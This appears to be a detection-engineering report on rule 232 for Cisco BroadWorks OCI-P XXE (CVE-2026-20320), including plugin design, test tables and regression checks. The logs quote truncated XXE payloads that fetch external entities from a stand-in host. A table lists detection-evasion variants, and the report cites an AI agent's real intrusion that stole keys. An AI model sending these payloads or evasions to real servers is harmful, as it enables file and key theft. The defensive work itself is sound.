# Rule 232 with an OCI-P MMT-DPI plugin: COMPLETE — `rules/232.broadworks_oci_xxe.xml`

Rule 232 (Cisco BroadWorks OCI-P XXE, CVE-2026-20320) rewritten to use a new MMT-DPI plugin, `ocip`, built with
plugin_generator's dev branch (`mmt-plugin` and its `mmt-plugin-generator` skill). The plugin scans each direction of
a TCP 2208 session as a stream, so the rule now catches a `<!DOCTYPE` split across TCP segments (V7), which the
payload-scan rule missed. 1 alert on each of the 8 attack variants, 0 on the 5 benign pcaps, last run under valgrind;
no regression. Every attack pcap is crafted.

## What changed

| | Old rule (`rules/232.broadworks_oci_xxe_payload.xml`, previous bundle) | New rule (`rules/232.broadworks_oci_xxe.xml`) |
|---|---|---|
| OCI-P over TCP | `#em_oci_xxe(tcp.p_payload, tcp.payload_len, tcp.dest_port)`: per-packet byte scan for `<!DOCTYPE` (ASCII, UTF-16) to port 2208 / `MMT_SEC_OCIP_PORT` | `(#is_exist(OCIP.has_dtd))&&(#is_exist(OCIP.is_request))`: the plugin reports `has_dtd` = 1 on the client segment where a DOCTYPE completes, across segments |
| OCI over SOAP (HTTP) | `processOCIMessage` ... `!DOCTYPE` in one segment | unchanged (`#em_232_soap_xxe(tcp.p_payload, tcp.payload_len)`): SOAP is HTTP, not the plugin's |
| Alert content | IP pair, port, payload | IP pair, payload, plus `OCIP.dtd`, `OCIP.command_type`, `OCIP.session_id` |
| Needs | MMT-DPI 1.10.2 | MMT-DPI 1.10.2 + `mmtp_ocip.so` in the plugin directory, `make gen_dpi`, mmt-security tools rebuilt |

`#is_exist()` keeps the `OCIP.*` attributes out of the event's implicit filter (an event otherwise runs only on
packets where every attribute it names is present), so the SOAP branch still runs on HTTP packets; for a number it
reads `value != 0`. Checked first with a throwaway rule (`((#is_exist(http.method))||(#em_x(tcp.p_payload, ...) == 1))`
alerted on non-HTTP packets).

## Plugin `ocip`

Project: `plugin_generator-ocip/ocip-plugin/project` (worktree of plugin_generator, branch `feat/ocip-plugin` from
`origin/dev` d91ba5f, uncommitted); copy in `plugin/` (`plugin.yaml`, `plugin.lock`, `src/ocip_impl.c`, `tests/`, and
`make_tests.py`, which writes the tests from the OCI-P messages, not from the plugin's output). Work folder with every
envelope, the capture and the evaluation: `plugin_generator-ocip/ocip-plugin/` (`REPORT.md`, `request.md`).

| Item | Value |
|---|---|
| Protocol | `OCIP` (label `ocip`; mmt-plugin registers the label upper-cased), id 960, `session_context` |
| Parent | TCP, source or destination port 2208, own classification at weight 4 (as `examples/ocpp`: the per-direction state needs every packet) |
| `OCIP.has_dtd` (U8) | on every payload segment: 1 when `<!DOCTYPE` (ASCII any case, UTF-16LE, UTF-16BE) ends in the segment's new bytes, searched over the direction's last 17 bytes + the segment, so a split keyword is found once, in its last segment; independent of the XML parse |
| `OCIP.dtd`, `OCIP.session_id`, `OCIP.command_type` (strings, 63 B) | from a bounded streaming XML tokenizer (no XML library, no entity resolution; per-message encoding guess: BOM, `<` NUL, else UTF-8) |
| `OCIP.is_request` (U8, extra, not in the DPI request) | 1 when the segment goes to port 2208 |
| Retransmission / reorder / gap | a segment with no new bytes (retransmission, or an earlier segment arriving late) is searched alone and reports `has_dtd` and `is_request` only; after lost bytes the scan restarts |
| Build/test | `mmt-plugin` 0.1.0 in `mmt-plugin-dev:local` (Ubuntu 24.04, mmt-dpi 1.10.2 at `/sdk/mmt`, gcc 13.3) |

## How the attack works and how the rule detects it (added on 2026-11-27, after the run)

_Added for [#62](https://github.com/montimage-projects/security-rule-generator/issues/62), after the run: written from the rule files and this report, with sources limited to those already recorded in the repository. Each rule file gained a matching `Attack:` / `Signal:` / `Sources:` header comment; no rule logic changed._

### Rule 232 (`rules/232.broadworks_oci_xxe.xml`, plugin version, and `rules/232.broadworks_oci_xxe_payload.xml`, payload-scan version) — Cisco BroadWorks OCI-P XML external entity attempt (CVE-2026-20320)

**Attack.** Cisco BroadWorks takes provisioning commands as XML documents (`<BroadsoftDocument protocol="OCI">`) over OCI-P on TCP 2208, and its OCI XML parser resolves external entities by default (CVE-2026-20320). An unauthenticated client sends a message whose `<!DOCTYPE>` declares an external entity, a parameter entity or an external DTD; the server fetches or reads it while parsing, which leaks local files, out of band (blind XXE). In "Operation Snowball", an AI agent used a crafted OCI request to an XSP on port 2208 to steal the server's private keys from a European telecom provider.

**Signal.** Client-to-server OCI-P on TCP 2208 that carries `<!DOCTYPE` (ASCII or UTF-16); or an OCI-over-SOAP request where `!DOCTYPE` follows `processOCIMessage` (the OCI document is HTML-escaped inside the SOAP body). One message is the attack, so there is no count or window. It is distinctive because OCI-P is schema based and legitimate OCI-P messages carry no DTD (assumed, not stated by any source), so any DOCTYPE in a client message is treated as the attack.

**Rule logic.** Both files are single-packet `THEN` properties with delay 0, and event 2 (`ip.src != ip.dst`) adds the IP pair. In `232.broadworks_oci_xxe_payload.xml`, event 1 is `em_oci_xxe(tcp.p_payload, tcp.payload_len, tcp.dest_port) == 1`: a per-packet byte search for `<!DOCTYPE` (ASCII, UTF-16LE/BE) when the destination port is 2208 or `MMT_SEC_OCIP_PORT`, else `processOCIMessage` followed by `!DOCTYPE` in the same segment. In `232.broadworks_oci_xxe.xml`, event 1 is `(#is_exist(OCIP.has_dtd) && #is_exist(OCIP.is_request)) || em_232_soap_xxe(tcp.p_payload, tcp.payload_len) == 1`: the `ocip` MMT-DPI plugin (protocol `OCIP`, fixed port 2208) scans each direction as a stream and sets `has_dtd` on the client segment where a DOCTYPE completes (ASCII in any case, UTF-16LE/BE), even across segments, while the SOAP branch stays a per-segment scan; its event 2 also prints `OCIP.dtd`, `OCIP.command_type` and `OCIP.session_id` when present.

**Look-alikes.** Both versions gave 0 alerts on normal OCI-P sessions (authentication, login, UserGet and replies), normal OCI-over-SOAP, an HTML page with a DOCTYPE, a server-to-client DOCTYPE from 2208, and two unrelated HTTP traces. The plugin's `has_dtd` is a byte search, so a `<!DOCTYPE` inside an XML comment or CDATA, or in lower case, also alerts; the plugin also claims any TCP session on port 2208 whatever it carries. A non-BroadWorks XML service on 2208 that sends DTDs would alert (not tested).

**Evasions.** The payload-scan version misses `<!DOCTYPE` split across segments (V7, 3-way split and UTF-16 split: 0 alerts) and lower-case `<!doctype` (0 alerts); the plugin version caught all of these and every other tested variant. Both miss TLS OCI-P on 2209 and HTTPS SOAP, and a SOAP request whose `processOCIMessage` and `!DOCTYPE` land in different segments (not tested). The plugin version only watches port 2208 (the `MMT_SEC_OCIP_PORT` override is gone), so OCI-P on another port is missed.

**Sources.**
- Attack: https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-bworks-xxe-uwUd7CEt — Cisco advisory: unauthenticated blind XXE through a crafted XML message to the OCI-P service.
- Attack: https://malbearlabs.com/posts/operation-snowball-inside-an-autonomous-ai-intrusion-campaign — Operation Snowball: crafted OCI request to an XSP on TCP 2208 used to steal private keys.
- Detection: https://kyberkit.com/en/articles/cisco-broadworks-xxe-exploited-cve-2026-20320 — advises hunting for unusual inbound XML messages to the OCI-P interface (port 2208) and outbound connections from the BroadWorks server.

**References.** Added on 2026-11-27 for #51, after the run: ids taken only from this bundle's files and `landing-page/data/attack-references.json`, without a web search.
- ATT&CK: none found — searched: this bundle's report.md and rule files, landing-page/data/attack-references.json
- CVE: CVE-2026-20320 https://www.cve.org/CVERecord?id=CVE-2026-20320 — OCI XML parser in Cisco BroadWorks allows external entity resolution, letting a remote attacker read sensitive files


## Checks

| Check | Command / evidence | Observed | Status |
|---|---|---|---|
| Plugin loop (SKILL.md Step 4) | `mmt-plugin validate / generate / build / test --json` (work folder `runs/run-1..3`) | green on every run; final `test`: 28/28 (11 packet tests, each also `through` `tcp:dport=2208`; 8 session tests) | PASS |
| Plugin sessions | `tests/session-*.yaml` | split DOCTYPE (V7 cut), benign 6-message session, UTF-16 split at an odd byte, DTD in a 2nd message + its retransmission (`has_dtd` 1 again), 2 messages in 1 segment, lost bytes, server DOCTYPE (`is_request` 0), a 126-packet session (50 benign packets, then the split DOCTYPE with 70 s idle between halves: the session-data-hook path after mmt-dpi's 40 classification packets) | PASS |
| Tests bite | flipped expectation; build without the carried tail | exit 6; `session-split-doctype` and `session-utf16-split` fail (`has_dtd: expected 1, got 0`) | PASS |
| Reorder fix (review) | `attack_v10_reordered.pcap`: the half holding the whole DOCTYPE sent after the other half | before the fix: old rule 1, new rule 0 (weaker); after (`runs/run-3`): new rule 1 | PASS |
| Sanitizers | `mmt-plugin test --sanitize` (`runs/run-3`) | 28/28; 28209 truncated/random/corrupted-session packets under ASan/UBSan, 0 crashes | PASS |
| Plugin on capture | `mmt-plugin run capture.pcap` (11 lab pcaps merged, synthetic) | 101 frames, 50 OCIP; `has_dtd` on 23/23 payload segments of 2208; `dtd` 8 | PASS |
| Capture evaluation | `pcap_eval.py --synthetic` with tshark 4.2.2, `-d tcp.port==2208,xml` (`eval/pcap_eval-report.md`) | PASS, recall 23/23, 0 drift | PASS |
| tshark cross-check | `xml.doctype` vs `has_dtd` per frame (`eval/tshark-crosscheck.md`) | 22/23 agree; frame 61 (V7 2nd segment): tshark sees no DOCTYPE, plugin does | PASS |
| Load on the target | `objdump -T mmtp_ocip.so` | needs only `GLIBC_2.17`: the 24.04 build loads on `rulegen` (Ubuntu 22.04) | PASS |
| Install | `mmt-plugin install --prefix <build>/prefix`, then copied into `rulegen:/opt/mmt/plugins/` (container only) | sha256 `e42c28937efdfc3c542f86c66400f9dbf0487a2784f3ee7af0e09072b6018aee` (same in the container) | PASS |
| `make gen_dpi` + rebuild | in a copy of the sandbox (`mmt-security-ocip`); objects removed, `make` | header lists `OCIP` (960); `compile_rule` without the rebuild: `HALT_SEC: Protocol OCIP has not implemented yet` | PASS |
| DPI declared | `dpi_lookup.py check OCIP.has_dtd OCIP.dtd OCIP.command_type OCIP.session_id OCIP.is_request` (`logs/probe.log`) | 5/5 OK; the brief's literal `dpi_lookup.py check ocip.has_dtd` prints `MISSING-PROTO` (names are case-sensitive, the plugin registers `OCIP`) | PASS (as `OCIP.*`) |
| DPI extracted | `probe_attrs.sh` on V2 (check pcap), V7, V6, benign_ocip, benign_html_doctype (`logs/probe.log`) | V2: has_dtd 1, dtd `<!DOCTYPE BroadsoftDocument [<!ENTITY % ext SYSTEM "http://203.`, AuthenticationRequest, a1b2c3d4e5f6; V7: has_dtd on 3 segments, dtd on 1; V6: session_id `s1`; benign_ocip: 6 segments, dtd 0 | PASS |
| Compile (-Werror) + lint | `lab/run_test.sh rules/232.broadworks_oci_xxe.xml --valgrind` (`logs/test-new-valgrind.log`) | `PASS compile`, `PASS lint`, `PASS info` (9 variables) | PASS |
| Runtime | same, valgrind `--error-exitcode=99` | exit 0 on all 13 pcaps | PASS |
| Detection, 8 attack variants | same | 1 alert each (table below) | PASS |
| False positives, 5 benign | same | 0 each | PASS |
| Extra variants (not in the brief) | `lab/pcaps-extra/` (`logs/test-extra.log`) | new rule 1 alert on each of 5; old rule misses 3 | PASS |
| Regression before | final plugin installed, new header, every rule recompiled, **old** rule 232 and its old expect (`regression.sh`) | 1 failing of 37: `19.SQLI 13` (= pre-plugin baseline) | PASS |
| `check/` registration | `add_check.sh --id 232 --pcap check/pcap/232.broadworks_oci_xxe.pcap` (expect refreshed; old one kept in `logs/`) | `make _check.232.broadworks_oci_xxe => OK` | PASS |
| Regression after | new rule 232, `regression.sh`, `comm -13 before after` | 1 failing of 37: `19.SQLI 13`; 0 new failures | PASS |

## Old vs new rule, alert counts

Same sandbox (new header, plugin installed), `lab/run_test.sh <rule>`; logs `test-old.log`, `test-new-valgrind.log`,
`test-extra.log`.

| Pcap | Kind | Old (payload scan) | New (plugin) |
|---|---|---:|---:|
| `attack_v1_file_entity` | external general entity `file://` | 1 | 1 |
| `attack_v2_oob_param` (= check pcap) | OOB parameter entity | 1 | 1 |
| `attack_v3_ext_dtd` | external DTD subset | 1 | 1 |
| `attack_v4_public_ws` | `PUBLIC` + tabs/newlines | 1 | 1 |
| `attack_v4b_charref` | `&#x53;YSTEM` obfuscation | 1 | 1 |
| `attack_v5_soap` | OCI over SOAP (HTTP 80) | 1 | 1 (SOAP branch) |
| `attack_v6_utf16` | UTF-16LE + BOM | 1 | 1 |
| **`attack_v7_split`** | `<!DOC` / `TYPE` in 2 TCP segments | **0** | **1** (packet 5, the 2nd segment) |
| `benign_ocip` | Authentication/Login/UserGet + replies | 0 | 0 |
| `benign_soap` | OCI over SOAP, no DTD | 0 | 0 |
| `benign_html_doctype` | HTML DOCTYPE page; server→client DOCTYPE from 2208 | 0 | 0 |
| `http_1flow_p30` (repo) | HTTP | 0 | 0 |
| `http_mal` (repo) | HTTP | 0 | 0 |
| *extra* `attack_v7b_split_utf16` | UTF-16 keyword cut mid code unit | 0 | 1 |
| *extra* `attack_v7c_split3` | `<!D` / `OCT` / `YPE` in 3 segments | 0 | 1 |
| *extra* `attack_v8_second_message` | benign message, then XXE, one connection | 1 | 1 |
| *extra* `attack_v9_lowercase` | `<!doctype` | 0 | 1 |
| *extra* `attack_v10_reordered` | the half with the whole DOCTYPE arrives after the other half | 1 | 1 (0 before the run-3 fix) |

V7 alert (`logs/alerts-v7.txt`, payload elided):
`..."event_1":{"counter":5,"attributes":[["tcp.payload_len",306],["tcp.p_payload","…"],["OCIP.has_dtd",1],["OCIP.is_request",1]]},"event_2":{...["ip.src","198.51.100.23"],["ip.dst","192.0.2.10"],["OCIP.dtd","<!DOCTYPE BroadsoftDocument SYSTEM .http://203.0.113.50/oci.dtd"],["OCIP.command_type","AuthenticationRequest"],["OCIP.session_id","a1b2c3d4e5f6"]]}`

## Provenance

- Every attack and benign OCI-P pcap is **crafted** with Scapy: `lab/gen_pcaps.py` (from the previous bundle,
  byte-identical pcaps) and `lab/gen_extra_pcaps.py` (V7b, V7c, V8, V9, V10). RFC 5737 addresses; message framing from
  lukebeer/broadworks-ocip. No public PoC or capture exists. `http_1flow_p30.pcap` and `http_mal.pcap` are the repo's.
- Evidence pcap: `check/pcap/232.broadworks_oci_xxe.pcap`, SHA-256 `a4b1b05ee88ffb80d2e9bd07ec348fe813d6eb469a7f3487a3ced3ea8ecb8560` (= V2).
- Environment: `rulegen` container (`mmt-rulegen-dev:local`, Ubuntu 22.04, MMT-DPI 1.10.2); sandbox copy
  `~/.cache/mmt-rule-generator/20261117-153111/mmt-security-ocip` (from the rule-232 sandbox, upstream main a78a4fd);
  the original sandbox is untouched. Plugin built and tested in `mmt-plugin-dev:local`.

## Limits and findings

- **Protocol name is `OCIP`, not `ocip`.** mmt-plugin registers the label upper-cased (`semantics/analyse.py`) and
  mmt-security resolves names with `strcmp`, so rules write `OCIP.has_dtd`; `ocip.has_dtd` does not compile. Worth an
  issue on plugin_generator (a lower-case registered name, or doc) — not filed.
- **Regenerating `mmt_dpi.h` is a big change**: the committed header is from MMT-DPI 1.7.10; `make gen_dpi` against
  1.10.2 reorders attribute gids of every protocol, and `compile_rule`/`rule_info` must be rebuilt (their objects do
  not depend on the header) and every `rules/*.so` recompiled. The regression "before" was taken after all that, with
  the old rule: same single pre-existing failure, so neither the header nor the plugin broke a check.
- The rule needs the plugin: without `mmtp_ocip.so` (and `gen_dpi`) it does not compile. Shipping it in
  Montimage/mmt-security means shipping or documenting the plugin.
- `MMT_SEC_OCIP_PORT` is gone: the OCI-P port (2208) is fixed in the plugin. TLS OCI-P (2209) and HTTPS SOAP are not
  seen; OCI over SOAP stays a per-segment payload scan (a split `processOCIMessage`/`!DOCTYPE` is missed).
- `has_dtd` is a byte search: a `<!DOCTYPE` inside a comment or CDATA also counts (by design, never weaker than the old
  rule); it also counts a lower-case keyword, which a conformant parser rejects. ASSUMED as before: legitimate OCI-P
  never carries a DTD.
- `is_request` is an attribute beyond the DPI request (needed to ignore server replies).
- Plugin values are one per segment (the first message that ends in it); `dtd` keeps 63 bytes. A segment with no new
  bytes reports `has_dtd` again, so a retransmitted attack segment alerts again (as with the old rule).
- The plugin claims every TCP session with port 2208 on either side (weight 4, ahead of mmt-dpi's HTTP), whatever it
  carries.
- Synthetic traffic only; no real BroadWorks server or capture.

## Decision

No approval needed. Optional: file the `OCIP` name-case finding on plugin_generator, and decide whether the plugin
goes upstream (montimage-projects/mmt-dpi or plugin_generator `examples/`) before rule 232 can use it in
Montimage/mmt-security. Nothing was committed, pushed or opened as a PR.
